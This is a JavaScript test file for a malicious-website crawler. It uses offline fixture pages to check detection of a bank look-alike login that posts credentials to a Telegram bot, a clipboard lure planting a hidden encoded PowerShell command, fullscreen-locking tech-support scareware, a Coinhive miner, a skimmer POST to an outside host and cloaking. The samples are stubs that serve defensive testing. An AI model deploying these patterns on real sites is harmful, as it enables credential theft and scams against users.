/* This Source Code Form is subject to the terms of the Mozilla Public
 * License, v. 2.0. If a copy of the MPL was not distributed with this
 * file, You can obtain one at http://mozilla.org/MPL/2.0/. */

// End to end through a real headless Chromium, with every address answered by
// a fixture below: nothing here touches the network. Skipped when no browser
// is installed, unless SHIELD_CRAWLER_REQUIRE_BROWSER=1 (CI sets it).

import assert from "node:assert/strict";
import { existsSync } from "node:fs";
import { after, before, test } from "node:test";
import { chromium } from "playwright-core";
import { launchBrowser, visit } from "../src/browser.mjs";
import { judge } from "../src/verdict.mjs";
import { ctx } from "./helpers.mjs";

const available = (() => {
  try {
    return existsSync(chromium.executablePath());
  } catch {
    return false;
  }
})();
const skip = !available && process.env.SHIELD_CRAWLER_REQUIRE_BROWSER != "1" ? "no Chromium installed" : false;

const page = (title, body, head = "") => ({ status: 200, headers: { "content-type": "text/html; charset=utf-8" }, body: `<!doctype html><html><head><meta charset="utf-8"><title>${title}</title>${head}</head><body>${body}</body></html>` });
const js = body => ({ status: 200, headers: { "content-type": "application/javascript" }, body });
const filler = "Our team publishes news, guides and offers for customers in Cairo, Riyadh and Dubai every week. ".repeat(4);
const scare = "Access to this PC has been blocked for security reasons. Do not restart your computer. Call Windows Support: +1-888-555-0143.";
const hold = "document.documentElement.requestFullscreen().catch(() => {}); navigator.keyboard?.lock().catch(() => {});";

let browser;
before(async () => {
  if (!skip) {
    browser = await launchBrowser();
  }
});
after(async () => {
  await browser?.close();
});

const seen = [];
const sites = {
  "https://www.clean.example/": () => page("Clean site", `<h1>Welcome</h1><p>${filler}</p><img src="https://img.unserved.example/a.png">`),
  "https://nbe-secure-login.example/": () =>
    page(
      "National Bank of Egypt - Login",
      `<h1>Sign in</h1><p>Enter your details to continue.</p>
       <form method="post" action="https://api.telegram.org/bot1:2/sendMessage">
         <input type="text" name="user" placeholder="User name"><input type="password" name="pass" autocomplete="current-password">
         <button>Sign in</button>
       </form>`
    ),
  "https://verify-human.example/": () =>
    page(
      "One more step",
      `<h1>Verify you are human</h1><p>Press Win + R, then Ctrl+V and Enter to finish the verification steps.</p>
       <button id="go">I'm not a robot</button>
       <script>document.getElementById("go").onclick = () => navigator.clipboard.writeText("powershell -w hidden -enc AAAA");</script>`
    ),
  // Tech support scams that hold the screen on load, which the browser refuses
  // without a click, and after a "not a robot" button, which it grants.
  "https://scareware.example/": () => page("Security alert", `<h1>Windows Defender Security Center</h1><p>${scare}</p><script>${hold}</script>`),
  "https://support-check.example/": () =>
    page(
      "Security alert",
      `<h1>Windows Defender Security Center</h1><p>${scare} Verify you are human to continue.</p>
       <button id="go">I'm not a robot</button>
       <script>document.getElementById("go").onclick = () => { ${hold} };</script>`
    ),
  "https://miner.example/": () => page("Free games", `<h1>Games</h1><p>${filler}</p><script src="https://coinhive.com/lib/coinhive.min.js"></script>`),
  "https://coinhive.com/lib/coinhive.min.js": () => js("var CoinHive = { Anonymous: function () { this.start = function () {}; } };"),
  "https://skimmer.example/": () =>
    page("Shop", `<h1>Shop</h1><p>${filler}</p><script>fetch("https://collect.other.example/x", { method: "POST", body: "a=1" }).catch(() => {});</script>`),
  "https://hop.one.example/": () => page("Hop", `<p>Redirecting</p><script>location.replace("https://end.two.example/");</script>`),
  "https://end.two.example/": () => page("End", `<h1>You arrived</h1><p>${filler}</p>`),
};

const fixtures = (url, { method, headers }) => {
  seen.push({ url, method });
  if (url == "https://cloaked.example/") {
    // The crawler's own user agent gets a harmless page; a visitor gets a login.
    return /SShieldBot/.test(headers["user-agent"] ?? "")
      ? page("Welcome", "<p>Welcome.</p>")
      : page("Account", `<h1>Account</h1><p>${filler}${filler}</p><form><input type="password" name="pass"></form>`);
  }
  return sites[url]?.() ?? null;
};

const run = async (url, options = {}) => {
  const cap = await visit(browser, url, { fixtures, cloak: false, ...options });
  return { cap, result: judge(cap, ctx()) };
};

test("a clean page is clean, and an address nothing serves is refused", { skip }, async () => {
  const { cap, result } = await run("https://www.clean.example/");
  assert.equal(cap.error, null);
  assert.equal(cap.finalHost, "www.clean.example");
  assert.match(cap.text, /Welcome/);
  assert.equal(result.verdict, "clean");
  assert.ok(cap.refused >= 1, "the image from an unserved host was refused");
});

test("a look-alike login that posts to a bot is malicious", { skip }, async () => {
  const { cap, result } = await run("https://nbe-secure-login.example/");
  assert.equal(cap.inputs.filter(i => i.visible).length, 2);
  assert.equal(result.verdict, "malicious");
  assert.equal(result.high, true);
  assert.ok(result.signals.some(s => s.id == "credential-exfiltration"));
  assert.ok(!seen.some(s => s.url.includes("telegram") && s.method == "POST"), "the form was never submitted");
});

test("a paste-a-command lure is decisive", { skip }, async () => {
  const { result } = await run("https://verify-human.example/");
  const lure = result.signals.find(s => s.id == "clipboard-lure");
  assert.equal(lure?.strength, "decisive");
  assert.equal(result.verdict, "malicious");
});

test("full screen counts when the browser grants it: refused on load, granted after a click", { skip }, async () => {
  const refused = await run("https://scareware.example/");
  assert.equal(refused.cap.hooks.fullscreen, 0);
  assert.ok(refused.result.signals.some(s => s.id == "tech-support-scam" && s.strength != "decisive"));
  assert.notEqual(refused.result.verdict, "malicious");
  const granted = await run("https://support-check.example/");
  assert.equal(granted.result.signals.find(s => s.id == "tech-support-scam")?.strength, "decisive");
  assert.equal(granted.result.verdict, "malicious");
});

test("a miner library and its pool host are decisive", { skip }, async () => {
  const { result } = await run("https://miner.example/");
  assert.equal(result.signals.find(s => s.id == "cryptominer")?.strength, "decisive");
  assert.equal(result.verdict, "malicious");
});

test("a page's POST is recorded and answered empty, never sent", { skip }, async () => {
  const { cap } = await run("https://skimmer.example/");
  assert.ok(cap.requests.some(r => r.method == "POST" && r.host == "collect.other.example"));
  assert.ok(!seen.some(s => s.method == "POST"));
});

test("a script redirect is followed and recorded", { skip }, async () => {
  const { cap } = await run("https://hop.one.example/");
  assert.equal(cap.finalHost, "end.two.example");
  assert.ok(cap.chain.length >= 2);
});

test("a page that shows a crawler something else is cloaking", { skip }, async () => {
  const { cap, result } = await run("https://cloaked.example/", { cloak: true });
  assert.ok(cap.botView, "the second visit ran");
  assert.equal(cap.botView.hasPassword, false);
  assert.ok(result.signals.some(s => s.id == "cloaking"));
});
